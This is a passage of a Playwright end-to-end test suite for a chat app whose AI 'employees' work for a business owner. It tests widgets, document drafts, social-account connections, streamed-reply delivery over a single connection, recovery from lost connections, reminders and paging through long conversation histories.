  await expect(reply.locator(".aui-md")).not.toHaveCount(0);
  const answerTheme = await reply.evaluate(el => {
    const style=getComputedStyle(el);
    return {primary:style.getPropertyValue("--primary").trim(), foreground:style.getPropertyValue("--primary-foreground").trim(), employee:style.getPropertyValue("--emp").trim()};
  });
  expect(answerTheme.primary).not.toBe("");
  expect(answerTheme.foreground).not.toBe("");
  expect(answerTheme.employee).not.toBe("");
  await expect(reply.locator('[data-gf-spec="fixture_bound_result"]')).toHaveCount(1);
  await expect(reply.getByText("Native bound result",{exact:true})).toBeVisible();
  await expect(reply.getByText("Intermediate native bound result",{exact:true})).toHaveCount(0);
  await expect(reply.getByRole("button",{name:/^(Export widget|Export settings|Share settings|Open generated content)$/})).toHaveCount(0);
  expect(await (await widget.locator("iframe").elementHandle()).contentFrame()).toBe(originalWidgetFrame);
  await expect(reply.locator('[data-gf-widget="fixture_local_state"]')).toHaveCount(1);
  await expect(reply.getByText("Fixture public reasoning summary",{exact:true})).toHaveCount(0);
  let sends=0;
  page.on("request",request=>{if(request.method()==="POST"&&/\/api\/managed-conversations\/[^/]+$/.test(new URL(request.url()).pathname)) sends++;});
  // Scroll the actual host into view before the frame click.
  await widget.scrollIntoViewIfNeeded();
  await frame.getByRole("button",{name:"Ask with selection"}).click();
  await expect(page.locator(".aui-composer-root textarea")).toHaveValue(/Fixture widget selection 5/);
  const interactive=page.locator('[data-gf-spec="fixture_interactive_spec"]');
  await expect(interactive.getByText("10",{exact:true})).toBeVisible();
  await interactive.scrollIntoViewIfNeeded();
  await interactive.getByRole("checkbox",{name:"Include reserve"}).check();
  await expect(interactive.getByText("15",{exact:true})).toBeVisible();
  await interactive.getByRole("button",{name:"Use order quantity"}).click();
  await expect(page.locator(".aui-composer-root textarea")).toHaveValue(/Fixture spec quantity 15/);
  expect(sends).toBe(0);
  await expect(page.getByRole("button",{name:/^(Export widget|Export settings|Share settings|Open generated content)$/})).toHaveCount(0);
  await capture(page,"native-widget-chart",testInfo);
  await page.reload();
  await expect(page.locator('[data-gf-spec="fixture_bound_result"]')).toContainText("Fixture source stock",{timeout:30000});
  await expect(page.locator('[data-gf-widget="fixture_local_state"]').frameLocator("iframe").getByText("Total: 5",{exact:true})).toBeVisible({timeout:30000});
  await expect(interactive.getByRole("checkbox",{name:"Include reserve"})).toBeChecked();
  await expect(interactive.getByText("15",{exact:true})).toBeVisible();
  await page.locator(".aui-composer-root textarea").fill("Fixture revise native presentation");
  await page.locator(".aui-composer-root textarea").press("Enter");
  await expect(page.getByText("Fixture native presentation revised.",{exact:true})).toBeVisible({timeout:30000});
  const revised=page.locator("[data-slot=aui_assistant-message-root]",{hasText:"Fixture native presentation revised."});
  await expect(revised.getByText("Updated native bound result",{exact:true})).toBeVisible();
  const editedFrame=revised.locator('[data-gf-widget="fixture_local_state"]').frameLocator("iframe");
  await expect(editedFrame.getByText("Updated total: 0",{exact:true})).toBeVisible();
  await revised.locator('[data-gf-widget="fixture_local_state"]').scrollIntoViewIfNeeded();
  const persisted=page.waitForResponse(response=>response.url().endsWith("/widget-interactions") && response.request().method()==="POST" && response.ok());
  await editedFrame.getByRole("button",{name:"Add locally"}).click();
  await expect(editedFrame.getByText("Updated total: 5",{exact:true})).toBeVisible();
  await persisted;
  await page.reload();
  await expect(revised.getByText("Updated native bound result",{exact:true})).toBeVisible({timeout:30000});
  await expect(editedFrame.getByText("Updated total: 5",{exact:true})).toBeVisible();
  // Actual browser executor, same authorized result endpoint, no additional owner input.
  const previewReceipt=page.waitForResponse(response=>response.url().endsWith("/tool-results")&&response.request().method()==="POST");
  await page.locator(".aui-composer-root textarea").fill("Fixture preview native widget");
  await page.locator(".aui-composer-root textarea").press("Enter");
  const previewResponse=await previewReceipt;
  expect(previewResponse.status()).toBe(202);
  expect(previewResponse.request().postDataJSON().output).toMatchObject({ok:true,blank:false,width:320,errors:[]});
  await expect(page.getByText("Fixture independent work continued.",{exact:true})).toBeVisible();
});


test("what the owner types while a new chat is being created stays in the message box", async ({ page }) => {
  await signIn(page);
  const composer = page.locator(".aui-composer-root textarea");
  let create;
  const held = new Promise(resolve => { create = resolve; });
  await page.route(/\/api\/workforce\/[^/]+\/conversations$/, async route => { await held; await route.continue(); });
  await composer.fill("Hello");
  await composer.press("Enter");
  await expect(composer).toHaveValue("");
  // Every commit counts: a box that is locked for one frame loses the cursor and the rest of the sentence.
  await page.evaluate(() => {
    window.locked = 0;
    new MutationObserver(() => { if (document.querySelector(".aui-composer-root")?.closest("[inert]")) window.locked++; })
      .observe(document.body, { subtree: true, childList: true, attributes: true, attributeFilter: ["inert"] });
  });
  const words = "And check the milk before we open the doors";
  await composer.pressSequentially(words.slice(0, 10));
  create();
  await composer.pressSequentially(words.slice(10), { delay: 20 });
  await expect(page).toHaveURL(/#thread-/);
  await expect(page.getByText("I'll post what I find here, even if you close the app.")).toBeVisible({ timeout: 30000 });
  expect(await page.evaluate(() => window.locked)).toBe(0);
  await expect(composer).toHaveValue(words);
});

test("native Interactables document: create, owner edit, employee update, reload and restore",async({page},testInfo)=>{
  test.skip(!desktop(testInfo));
  test.setTimeout(120000);
  await signIn(page);
  const composer=page.locator(".aui-composer-root textarea");
  // Establish an ordinary conversation before the async frontend call.
  await composer.fill("Hello");
  await composer.press("Enter");
  await expect(page.locator(".aui-composer-root").getByRole("button",{name:"Send",exact:true})).toBeVisible({timeout:30000});
  const created=page.waitForResponse(r=>r.url().endsWith("/tool-results")&&r.request().method()==="POST");
  let written;const writing=new Promise(resolve=>{written=resolve;});
  await page.route("**/tool-results",async route=>{await writing;await route.continue();});
  await composer.fill("Fixture editable document");
  await expect(page.locator(".aui-composer-root").getByRole("button",{name:"Send",exact:true})).toBeEnabled();
  await composer.press("Enter");
  // The draft is a link in the conversation, and opens beside it while it is still being written.
  const link=name=>page.locator(".artifact-chip").filter({hasText:name}).last();
  await link("Fixture stock draft").click();
  const draft=page.locator(".document-workspace").filter({hasText:"Fixture stock draft"});
  await expect(draft.getByText("First version",{exact:true})).toBeVisible();
  await expect(draft.getByRole("button",{name:"Edit draft"})).toBeDisabled();
  written();
  expect((await created).status()).toBe(202);
  // Once written, the document that is already open can be edited.
  await draft.getByRole("button",{name:"Edit draft"}).click();
  // A long document scrolls to its end inside the panel, by the owner's own wheel.
  await draft.getByRole("textbox",{name:"Edit document draft"}).fill(Array.from({length:80},(_,i)=>"Step "+(i+1)).join("\n\n"));
  await draft.getByRole("button",{name:"Preview",exact:true}).click();
  await expect(draft.getByText("Step 80",{exact:true})).not.toBeInViewport();
  await draft.getByText("Step 1",{exact:true}).hover();
  await page.mouse.wheel(0,20_000);
  await expect(draft.getByText("Step 80",{exact:true})).toBeInViewport();
  await draft.getByRole("button",{name:"Edit draft"}).click();
  await draft.getByRole("textbox",{name:"Edit document draft"}).fill("Owner revised version");
  await draft.getByRole("button",{name:"Preview",exact:true}).click();
  await expect(draft.getByText("Owner revised version",{exact:true})).toBeVisible();
  await expect(page.locator(".aui-composer-root").getByRole("button",{name:"Send",exact:true})).toBeVisible({timeout:30000});
  const submitted=page.waitForRequest(r=>r.method()==="POST"&&/\/api\/managed-conversations\/[^/]+$/.test(new URL(r.url()).pathname));
  const updated=page.waitForResponse(r=>r.url().endsWith("/tool-results")&&r.request().method()==="POST");
  await composer.fill("Fixture revise editable document");
  await expect(page.locator(".aui-composer-root").getByRole("button",{name:"Send",exact:true})).toBeEnabled();
  await composer.press("Enter");
  expect((await submitted).postDataJSON().documentTool).toMatchObject({name:"update_document_draft",parameters:{properties:{id:expect.any(Object),markdown:expect.any(Object)}}});
  expect((await updated).status()).toBe(202);
  const revised=page.locator(".document-workspace").filter({hasText:"Fixture revised stock draft"});
  // Still open, it follows the employee's new version.
  await expect(revised.getByText("Owner revised version",{exact:true})).toBeVisible();
  await expect(page.locator(".document-workspace")).toHaveCount(1);
  await expect(page.locator(".panel .t b")).toHaveText("Fixture revised stock draft");
  await page.reload();
  await link("Fixture revised stock draft").click({timeout:30000});
  await expect(revised.getByText("Owner revised version",{exact:true})).toBeVisible();
  await page.getByRole("button",{name:"Restore this version"}).first().click();
  // Native restore replaces the entire live state, including the title.
  await expect(page.locator(".document-workspace").last().getByRole("heading",{name:"Fixture stock draft",exact:true})).toBeVisible();
  await expect(page.locator(".document-workspace").last().getByText("First version",{exact:true})).toBeVisible();
  await expect(page.locator(".document-workspace").last().getByRole("button",{name:"Edit draft",exact:true})).toBeEnabled();
  await capture(page,"interactable-restored",testInfo);
});

for(const [service,title] of [["instagram","Instagram"],["facebook","Facebook"]])test(title+" uses the existing shared connection row and native owner callback",async({page},testInfo)=>{
  await signIn(page);
  let linked=false,completed=0;
  await page.route("**/api/workspace/social/"+service,async route=>{
    expect(route.request().headers().authorization).toMatch(/^Bearer /);
    if(route.request().method()==="POST"){
      const body=route.request().postDataJSON();
      if(body.action==="start")return route.fulfill({json:{url:"https://connect.composio.dev/link/fixture"}});
      expect(body).toEqual({action:"complete",sessionUri:"opaque-fixture"});
      linked=true;completed++;
    }else if(route.request().method()==="DELETE")linked=false;
    return route.fulfill({json:{state:linked?"connected":"disconnected"}});
  });
  await page.route("https://connect.composio.dev/**",route=>route.fulfill({status:303,headers:{location:url()+"/#social-consent?session_uri=opaque-fixture"}}));
  if(!desktop(testInfo))await page.getByRole("button",{name:/Open menu/}).click();
  await page.getByRole("button",{name:"Connections",exact:true}).click();
  const available=page.getByRole("region",{name:"Available connections"});
  const row=available.getByRole("button",{name:"Connect "+title,exact:true});
  await expect(row).toHaveClass("lrow conn");
  await expect(row.getByText("Connect",{exact:true})).toBeVisible();
  await row.click();
  const linkedRow=page.getByRole("region",{name:"Connected",exact:true}).getByRole("button",{name:title,exact:true});
  await expect(linkedRow).toBeVisible();
  expect(completed).toBe(1);
  await linkedRow.click();
  await expect(page.getByRole("button",{name:"Disconnect "+title})).toBeVisible();
  await page.getByRole("button",{name:"Disconnect "+title}).click();
  await page.getByRole("alertdialog").getByRole("button",{name:"Disconnect",exact:true}).click();
  await expect(row).toBeVisible();
  await noHorizontalScroll(page);
});

// One message is one connection (docs/chat-delivery-147.md): the request that sends it brings the answer back. OpenAI starts
// about three seconds after it accepts a message and sends each piece once, so whoever is not listening then misses it. The
// app's own "changed" signal arrives while a message is sent, and again when the work starts.
const pieces = label => "OneConnectionReply " + label + ": " + Array.from({ length: 20 }, (_, i) => "piece " + (i + 1)).join(", ") + ".";
/** Records every connection a chat opens, and every live piece of an answer that arrives on one. */
async function watchWire(page) {
  await page.evaluate(() => {
    const original = window.fetch.bind(window);
    window.wire = { opened: [], pieces: {} };
    window.fetch = async (url, init) => {
      const { pathname } = new URL(String(url), location.href), method = init?.method ?? "GET";
      const listens = /^\/api\/managed-conversations\/[^/]+\/events$/.test(pathname);
      const sends = method === "POST" && /^\/api\/(managed-conversations\/[^/]+(\/tool-results|\/approvals)?|workforce\/[^/]+\/conversations)$/.test(pathname);
      if (!listens && !sends) return original(url, init);
      const { wire } = window;
      const line = { does: sends ? "send" : "listen", mode: new Headers(init?.headers).get("X-AICafe-Stream"), at: Math.round(performance.now()), open: true };
      wire.opened.push(line);
      const response = await original(url, init).catch(error => { line.open = false; throw error; });
      line.status = response.status;
      if (!response.body) { line.open = false; return response; }
      const decoder = new TextDecoder(), reader = response.body.getReader();
      let read = "";
      return new Response(new ReadableStream({
        start(controller) { line.drop = () => { line.open = false; controller.error(new TypeError("The connection was lost")); void reader.cancel().catch(() => {}); }; },
        async pull(controller) {
          const { done, value } = await reader.read().catch(error => { line.open = false; throw error; });
          if (!line.open) return;
          if (done) { line.open = false; return controller.close(); }
          read += decoder.decode(value, { stream: true });
          for (let end; (end = read.indexOf("\n\n")) >= 0; read = read.slice(end + 2)) {
            const data = /^data: (.*)$/m.exec(read.slice(0, end))?.[1], event = data && JSON.parse(data);
            if (event?.type === "agent.session.turn.output_text.delta") wire.pieces[event.item_id] = (wire.pieces[event.item_id] ?? "") + event.text;
          }
          controller.enqueue(value);
        },
        cancel(reason) { line.open = false; return reader.cancel(reason); },
      }), response);
    };
  });
}
/** What went over the wire by the moment the whole answer stood on the screen. */
const wireWhenAnswered = (page, label) => page.waitForFunction(({ answer, bubble }) =>
  [...document.querySelectorAll(bubble)].some(element => element.textContent.includes(answer)) && JSON.stringify(window.wire),
  { answer: pieces(label), bubble: savedMessage }, { timeout: 40_000, polling: "raf" }).then(async handle => {
  const wire = JSON.parse(await handle.jsonValue());
  console.log("ONE_CONNECTION " + JSON.stringify({ label, opened: wire.opened, live: Object.values(wire.pieces).map(text => text.length) }));
  return wire;
});
const providerView = async (request, page) => {
  const session = await page.evaluate(() => decodeURIComponent(location.hash.replace("#thread-", "")));
  return (await request.get(process.env.OWNER_APP_AGENTS.replace(/\/v1$/, "") + "/fixture/one-connection?id=" + session)).json();
};
async function sendMessage(page, text) {
  await page.locator(".aui-composer-root textarea").fill(text);
  await page.locator(".aui-composer-root").getByRole("button", { name: /^Send(?: direction)?$/ }).click();
}
/** Opens the seeded chat and waits until it rests: no connection of its own is left open. */
async function openAtRest(page, request, testInfo) {
  if (!desktop(testInfo)) await page.getByRole("button", { name: /Open menu/ }).click();
  await page.locator(".conv-item", { hasText: "Ready for Saturday's rush?" }).click();
  await expectSavedThread(page);
  await expect.poll(async () => (await providerView(request, page)).observers, { timeout: 15_000 }).toBe(0);
  await watchWire(page);
}
/** Every "changed" the page is told, as the owner's own message and OpenAI's notices set it off. */
function changesTold(page) {
  const told = [];
  page.on("websocket", socket => socket.on("framereceived", ({ payload }) => {
    if (String(payload).includes('"changed"')) told.push(Date.now());
  }));
  return told;
}

test("one message is one connection, whatever the app is told while it is sent and answered", async ({ page, request }, testInfo) => {
  const told = changesTold(page), label = "first " + testInfo.project.name;
  await signIn(page);
  await openAtRest(page, request, testInfo);
  const before = await providerView(request, page), start = Date.now();
  await sendMessage(page, "UI one connection " + label);
  await page.waitForFunction(() => window.wire.opened.some(line => line.does === "send" && line.status >= 200 && line.status < 300));
  // Accepted: the employee shows as working until OpenAI starts, with nothing left for the owner to wait on.
  await page.waitForTimeout(1500);
  await expect.soft(page.locator('[data-slot="aui_assistant-message-indicator"]')).toBeVisible();
  await expect.soft(page.getByText("Waiting for confirmation…", { exact: true })).toHaveCount(0);
  const wire = await wireWhenAnswered(page, label);
  // Without these two the test would prove nothing: they are what used to cut the answer off.
  expect(told.filter(at => at >= start).length, "changed signals during the message").toBeGreaterThanOrEqual(2);
  expect.soft(wire.opened.map(line => line.does), "connections for one message").toEqual(["send"]);
  expect.soft(Object.values(wire.pieces), "live pieces of the answer").toEqual([pieces(label)]);
  // Then the chat rests again. OpenAI's notice that it finished may have it read once more, briefly.
  await page.waitForTimeout(4000);
  const after = JSON.parse(await page.evaluate(() => JSON.stringify(window.wire.opened)));
  console.log("ONE_CONNECTION_AFTER " + JSON.stringify(after));
  expect.soft(after.filter(line => line.open)).toEqual([]);
  expect.soft(after.length - wire.opened.length, "reads after the answer").toBeLessThanOrEqual(1);
  expect(await providerView(request, page)).toEqual({ inputs: (before.inputs ?? 0) + 1, finished: (before.finished ?? 0) + 1, observers: 0 });
  await page.reload();
  await expect(page.locator('[data-slot="aui_user-message-root"]', { hasText: "UI one connection " + label })).toHaveCount(1, { timeout: 30_000 });
  await expect(page.locator(savedMessage, { hasText: pieces(label) })).toHaveCount(1);
});

test("a change heard while a message is on its way opens nothing beside it", async ({ page, request }, testInfo) => {
  const told = changesTold(page), label = "slow " + testInfo.project.name;
  await signIn(page);
  await openAtRest(page, request, testInfo);
  // The app has the message and says so to every open page. On a slow phone that word can arrive before the message's own reply.
  await page.evaluate(() => {
    const original = window.fetch;
    window.fetch = async (url, init) => {
      const response = await original(url, init);
      if (init?.method === "POST" && /\/managed-conversations\/[^/]+$/.test(String(url))) {
        await new Promise(resolve => setTimeout(resolve, 1500));
        window.replied = Date.now();
      }
      return response;
    };
  });
  const start = Date.now();
  await sendMessage(page, "UI one connection " + label);
  const wire = await wireWhenAnswered(page, label), replied = await page.evaluate(() => window.replied);
  expect(told.filter(at => at >= start && at < replied).length, "changed signals before the reply").toBeGreaterThanOrEqual(1);
  expect.soft(wire.opened.map(line => line.does)).toEqual(["send"]);
  expect.soft(Object.values(wire.pieces)).toEqual([pieces(label)]);
});

test("a message sent while the employee works joins on the connection that is already receiving", async ({ page, request }, testInfo) => {
  const first = "busy " + testInfo.project.name, second = "joined " + testInfo.project.name;
  await signIn(page);
  await openAtRest(page, request, testInfo);
  await sendMessage(page, "UI one connection " + first);
  await page.waitForFunction(() => Object.values(window.wire.pieces).some(text => text.includes("piece 3")), undefined, { timeout: 20_000 });
  await sendMessage(page, "UI one connection " + second);
  await wireWhenAnswered(page, first);
  const wire = await wireWhenAnswered(page, second);
  expect.soft(wire.opened.map(line => line.does), "connections for two messages").toEqual(["send", "send"]);
  expect.soft(Object.values(wire.pieces), "live pieces of both answers").toEqual([pieces(first), pieces(second)]);
});

test("a new chat and the answer to a question each come back on the request that sent them", async ({ page, request }, testInfo) => {
  await signIn(page);
  await watchWire(page);
  await sendMessage(page, "UI one connection question");
  const card = questionCard(page, "How many liters came in today?");
  const started = await page.waitForFunction(said => Object.values(window.wire.pieces).includes(said) && JSON.stringify(window.wire),
    "OneConnectionReply needs a number.", { timeout: 30_000, polling: "raf" }).then(async handle => JSON.parse(await handle.jsonValue()));
  await expect(card).toBeVisible({ timeout: 30_000 });
  console.log("ONE_CONNECTION_NEW " + JSON.stringify(started));
  expect.soft(started.opened.map(line => line.does), "connections for a new chat").toEqual(["send"]);
  await expect.poll(async () => (await providerView(request, page)).observers, { timeout: 15_000 }).toBe(0);
  await page.waitForTimeout(3000);
  await page.evaluate(() => { window.wire = { opened: [], pieces: {} }; });
  await answerQuestion(card, { text: "12 liters" });
  const answered = await wireWhenAnswered(page, "answered");
  expect.soft(answered.opened.map(line => line.does), "connections for an answered question").toEqual(["send"]);
  expect.soft(Object.values(answered.pieces)).toEqual([pieces("answered")]);
});

test("a lost connection or a closed app never loses the answer or sends the message twice", async ({ page, browser, request }, testInfo) => {
  test.setTimeout(120_000);
  const lost = "lost " + testInfo.project.name, closed = "closed " + testInfo.project.name;
  await signIn(page);
  await openAtRest(page, request, testInfo);
  const before = await providerView(request, page);
  await sendMessage(page, "UI one connection " + lost);
  await page.waitForFunction(() => window.wire.opened.some(line => line.does === "send" && line.status >= 200));
  // The phone changes networks after the message was accepted and before the employee starts.
  await page.evaluate(() => window.wire.opened.filter(line => line.open).forEach(line => line.drop?.()));
  const wire = await wireWhenAnswered(page, lost);
  expect.soft(wire.opened.map(line => line.does), "one send, then one line to pick it up again").toEqual(["send", "listen"]);
  expect.soft(Object.values(wire.pieces)).toEqual([pieces(lost)]);
  await expect.poll(async () => (await providerView(request, page)).observers, { timeout: 15_000 }).toBe(0);
  const id = await page.evaluate(() => location.hash);
  await sendMessage(page, "UI one connection " + closed);
  await page.waitForFunction(() => Object.values(window.wire.pieces).some(text => text.includes("piece 2")), undefined, { timeout: 20_000 });
  await page.close();
  const back = await browser.newPage(testInfo.project.use);
  try {
    await signIn(back);
    await back.goto(url() + "/" + id);
    await expect(back.locator(savedMessage, { hasText: pieces(closed) })).toHaveCount(1, { timeout: 30_000 });
    await expect(back.locator(savedMessage, { hasText: pieces(lost) })).toHaveCount(1);
    for (const label of [lost, closed]) await expect(back.locator('[data-slot="aui_user-message-root"]', { hasText: "UI one connection " + label })).toHaveCount(1);
    await expect.poll(async () => { const { inputs, finished } = await providerView(request, back); return [inputs, finished]; }, { timeout: 15_000 })
      .toEqual([(before.inputs ?? 0) + 2, (before.finished ?? 0) + 2]);
  } finally { await back.close(); }
});

/** The chat's opening line has all of it but the word that nothing is running, until the page says so. */
const holdRest = page => page.evaluate(() => {
  const original = window.fetch.bind(window);
  window.fetch = async (url, init) => {
    const result = await original(url, init);
    if (window.releaseIdle || new Headers(init?.headers).get("X-AICafe-Stream") !== "active") return result;
    const body = await result.text();
    const boundary = body.lastIndexOf("data:", body.indexOf("aicafe.stream.idle"));
    if (boundary < 1) throw new Error("Expected idle after a saved snapshot");
    const encoder = new TextEncoder();
    return new Response(new ReadableStream({
      start(controller) {
        controller.enqueue(encoder.encode(body.slice(0, boundary)));
        window.releaseIdle = () => {
          controller.enqueue(encoder.encode(body.slice(boundary)));
          controller.close();
        };
      },
    }));
  };
});

test("a delayed idle tail cannot swallow a later confirmed send", async ({ page }, testInfo) => {
  test.skip(!desktop(testInfo));
  await signIn(page);
  await holdRest(page);
  await page.locator(".conv-item", { hasText: "Ready for Saturday's rush?" }).click();
  await expectSavedThread(page);
  const input = page.getByRole("textbox", { name: /Message Luna/ });
  const messages = page.locator('[data-slot="aui_message-text"]', { hasText: "FollowupLatencyReply" });
  const prior = await messages.count();
  const accepted = page.waitForResponse(r => r.request().method() === "POST" && /\/api\/managed-conversations\/[^/]+$/.test(r.url()));
  await input.fill("UI latency follow-up delayed boundary");
  await input.press("Enter");
  expect((await accepted).status()).toBe(202);
  await page.evaluate(() => new Promise(resolve => requestAnimationFrame(() => { window.releaseIdle(); resolve(); })));
  await expect(page.locator('[data-slot="aui_user-message-root"]', { hasText: "delayed boundary" })).toHaveCount(1);
  await expect(messages).toHaveCount(prior + 1, { timeout: 8000 });
});

test("a remote answer and archive during catalog refresh reach the parked reader", async ({ page, browser }, testInfo) => {
  test.skip(!desktop(testInfo));
  const writer = await browser.newPage();
  const title = "Ready for Saturday's rush?";
  const archived = p => p.locator(".sect", { hasText: "Archived" }).locator("..").locator(".conv-item", { hasText: title });
  const answers = p => p.locator('[data-slot="aui_message-text"]', { hasText: "FollowupLatencyReply" });
  const change = async name => {
    await writer.getByRole("button", { name: "Actions for " + title, exact: true }).click();
    const saved = writer.waitForResponse(r => r.url().endsWith("/thread") && r.request().method() === "PATCH");
    await writer.getByRole("menuitem", { name, exact: true }).click();
    expect((await saved).ok()).toBeTruthy();
  };
  try {
    for (const p of [writer, page]) {
      await signIn(p);
      await p.locator(".conv-item", { hasText: title }).click();
      await expectSavedThread(p);
    }
    const prior = await answers(page).count();
    // Lose one hint. Hold the resulting full read while another device
    // changes both the session history and its thread-list classification.
    await page.route("**/api/managed-conversations?activity", route => route.abort(), { times: 1 });
    const held = await holdNextRequest(page, "**/api/managed-conversations", r => r.method() === "GET");
    try {
      await held.started;
      const input = writer.getByRole("textbox", { name: /Message Luna/ });
      await input.fill("UI latency follow-up during catalog refresh");
      await input.press("Enter");
      await expect(answers(writer)).toHaveCount(prior + 1);
      await change("Archive");
      await expect(archived(writer)).toHaveCount(1);
    } finally {
      held.release();
      await held.unroute();
    }
    await expect(answers(page)).toHaveCount(prior + 1, { timeout: 8000 });
    await expect(archived(page)).toHaveCount(1, { timeout: 8000 });
    await change("Unarchive");
  } finally {
    await writer.close();
  }
});

test("a lost POST response while the initial idle marker is in flight reads back the answer once", async ({ page }, testInfo) => {
  test.skip(!desktop(testInfo));
  await signIn(page);
  await holdRest(page);
  await page.evaluate(() => {
    const original = window.fetch.bind(window);
    window.fetch = async (url, init) => {
      const result = await original(url, init);
      if (!window.lostResponse && init?.method === "POST" && result.status === 202 && /\/managed-conversations\/[^/]+$/.test(url)) {
        window.lostResponse = true;
        throw new TypeError("Connection lost after acceptance");
      }
      return result;
    };
  });
  await page.locator(".conv-item", { hasText: "Ready for Saturday's rush?" }).click();
  await expectSavedThread(page);
  const replies = page.locator('[data-slot="aui_message-text"]', { hasText: "FollowupLatencyReply" });
  const prior = await replies.count();
  const delivery = [];
  page.on("request", r => {
    if (r.method() === "POST" && /\/api\/managed-conversations\/[^/]+$/.test(r.url())) delivery.push("send");
    else if (r.headers()["x-aicafe-stream"] === "sending") delivery.push("listen");
  });
  const input = page.getByRole("textbox", { name: /Message Luna/ });
  await input.fill("UI latency follow-up ambiguous acknowledgement");
  await input.press("Enter");
  await page.waitForFunction(() => window.lostResponse, undefined, { timeout: 8000 });
  await page.evaluate(() => window.releaseIdle());
  await expect(replies).toHaveCount(prior + 1, { timeout: 8000 });
  // The reply that was lost carried the answer. One line listens for it instead, and the message is never sent again.
  expect(delivery).toEqual(["send", "listen"]);
});

test("presents 25 due owner questions as one actionable reminder", async ({ page }) => {
  await page.clock.install();
  // Isolate presentation from account admission. PostgreSQL contention is tested in business-records.
  const batches = [];
  await page.route("**/api/managed-conversations", async route => {
    const response = await route.fetch();
    const catalog = await response.json();
    const source = catalog.conversations.find(c => c.kind === "work");
    const requests = Array.from({ length: 25 }, (_, i) => ({
      type: "function_call", id: "fixture-" + i, turn_id: "opening", call_id: "opening-" + i,
      status: "completed", name: "prompt_user", arguments: { title: "Opening " + i,
        questions: [{ id: "q", prompt: "Confirm supply " + i + "?" }] },
    }));
    const questions = requests.map(q => ({ conversationId: source.id, callId: q.call_id,
      key: q.call_id, askedAt: Date.now() - 4 * 3600000, reminders: 0 }));
    await route.fulfill({ json: { activity: catalog.activity, questions, conversations: [
      { ...source, status: "idle", ownerActions: { approvals: [], requests } },
    ] } });
  });
  await page.route("**/api/managed-conversations/question-reminders", async route => {
    batches.push(route.request().postDataJSON());
    // A fast browser claims early. The authoritative server accepts the next minute.
    await route.fulfill({ json: { claimed: batches.length === 1 ? 0 : batches.at(-1).length } });
  });
  await signIn(page);
  await expect.poll(() => batches.length).toBe(1);
  await expect(page.locator(".deck .decision-top")).toContainText("1 of 25");
  await page.clock.fastForward(61000);
  const notice = page.locator(".toast");
  await expect(notice).toContainText("25 questions are waiting for your answer.");
  await notice.getByRole("button", { name: "Review" }).click();
  await expect(page.locator(".deck .decision-top")).toContainText("1 of 25");
  await noHorizontalScroll(page);
  expect(batches).toHaveLength(2);
  expect(batches[1]).toEqual(batches[0]);
  expect(new Set(batches[0].map(q => q.callId)).size).toBe(25);
  await page.unrouteAll({ behavior: "wait" });
});

// Use the real owner selection and saved-stream routes with the emulator's native cursor.
test("reopens a long supplier history on its recent page and loads older evidence without duplicates", async ({ page, request }, testInfo) => {
  test.setTimeout(120_000);
  const title = "Review the supplier archive for " + testInfo.project.name;
  const answerText = "I'll post what I find here, even if you close the app.";
  const answer = page.locator('[data-slot="aui_message-text"]').filter({ hasText: answerText });
  const select = async (title) => {
    if (!desktop(testInfo)) await page.getByRole("button", { name: /Open menu/ }).click();
    await page.locator(".conv-item", { hasText: title }).click();
  };
  await signIn(page);
  const composer = page.locator(".aui-composer-root textarea");
  await composer.fill(title);
  await composer.press("Enter");
  await expect(page).toHaveURL(/#thread-/);
  const id = new URL(page.url()).hash.slice("#thread-".length);
  await expect(answer).toBeAttached();
  await expect(page.getByRole("button", { name: "Stop", exact: true })).toHaveCount(0);
  const history = process.env.OWNER_APP_AGENTS.replace(/\/v1$/, "") + "/fixture/history";
  const seed = await request.post(history, { data: { id } });
  expect(seed.status(), await seed.text()).toBe(204);
  await select("Tuesday and Wednesday came in");
  await expect(page.locator(".title-pill")).toContainText("Leo");
  const reads = async () => {
    const response = await request.get(history + "?id=" + id);
    expect(response.ok()).toBeTruthy();
    return response.json();
  };
  if (!desktop(testInfo)) await page.getByRole("button", { name: /Open menu/ }).click();
  const row = page.locator(".conv-item", { hasText: title });
  const moreThreads = page.getByRole("button", { name: "Load more conversations" });
  // The complete suite leaves enough fixture conversations to page the rail
  // itself. Locate this thread before timing the history request.
  const locate = async () => {
    for (let pages = 0; pages < 8 && !(await row.count()); pages++) {
      await expect(row.or(moreThreads).first()).toBeVisible();
      // A page may already be loading: its button is disabled and disappears
      // when the last page arrives. Retry until the row shows or a click lands.
      await expect(async () => {
        if (await row.count()) return;
        await moreThreads.click({ timeout: 2_000 });
      }).toPass({ timeout: 30_000 });
    }
    await expect(row).toBeVisible();
  };
  await locate();
  const countBefore = (await reads()).length;
  const recent = page.waitForRequest(r => new URL(r.url()).pathname.endsWith("/" + id + "/events"));
  await page.evaluate(expected => document.addEventListener("click", () => {
    performance.mark("open-long-history");
    window.longHistoryFrame = new Promise(resolve => {
      const observer = new MutationObserver(() => {
        const rows = document.querySelectorAll('[data-slot="aui_message-text"]');
        if (![...rows].some(row => row.textContent.includes(expected) && row.getClientRects().length)) return;
        observer.disconnect();
        requestAnimationFrame(() => requestAnimationFrame(() =>
          resolve(Math.round(performance.now() - performance.getEntriesByName("open-long-history").at(-1).startTime))));
      });
      observer.observe(document.body, { childList: true, subtree: true, characterData: true, attributes: true });
    });
  }, { once: true, capture: true }), answerText);
  // The fixture lists the oldest conversations first (OpenAI lists the newest first), so a list refresh that lands now
  // takes this one back to a later page: find it again.
  await expect(async () => {
    await locate();
    await row.click({ timeout: 2_000 });
  }).toPass({ timeout: 60_000 });
  expect((await recent).headers()["x-aicafe-history"]).toBe("recent");
  await expect(answer).toHaveCount(1);
  const oldest = page.getByText("Archived supplier check 0", { exact: true });
  await expect(oldest).toHaveCount(0);
  const openingReads = (await reads()).slice(countBefore);
  expect(openingReads.every(entry => entry.descending)).toBe(true);
  const firstReads = openingReads.filter(entry => entry.count === 32);
  expect(firstReads.length).toBeLessThanOrEqual(2);
  expect(firstReads.length).toBeGreaterThan(0);
  console.log("LONG_HISTORY_RETURN", { browser: testInfo.project.name, frame: await page.evaluate(() => window.longHistoryFrame),
    pages: firstReads.length, decodedNativeBytes: firstReads.reduce((sum, entry) => sum + entry.bytes, 0) });

  const earlier = page.getByRole("button", { name: "Load earlier messages" });
  await expect(earlier).toBeEnabled();
  await earlier.focus();
  await earlier.press("Enter");
  await expect(page.getByText("Archived supplier check 60", { exact: true })).toHaveCount(1);
  await expect(earlier).toBeFocused();
  for (let pages = 0; pages < 8 && await earlier.count(); pages++) {
    await earlier.click();
    await expect(page.getByRole("button", { name: "Loading earlier messages" })).toHaveCount(0);
  }
  await expect(oldest).toHaveCount(1);
  await expect(answer).toHaveCount(1);
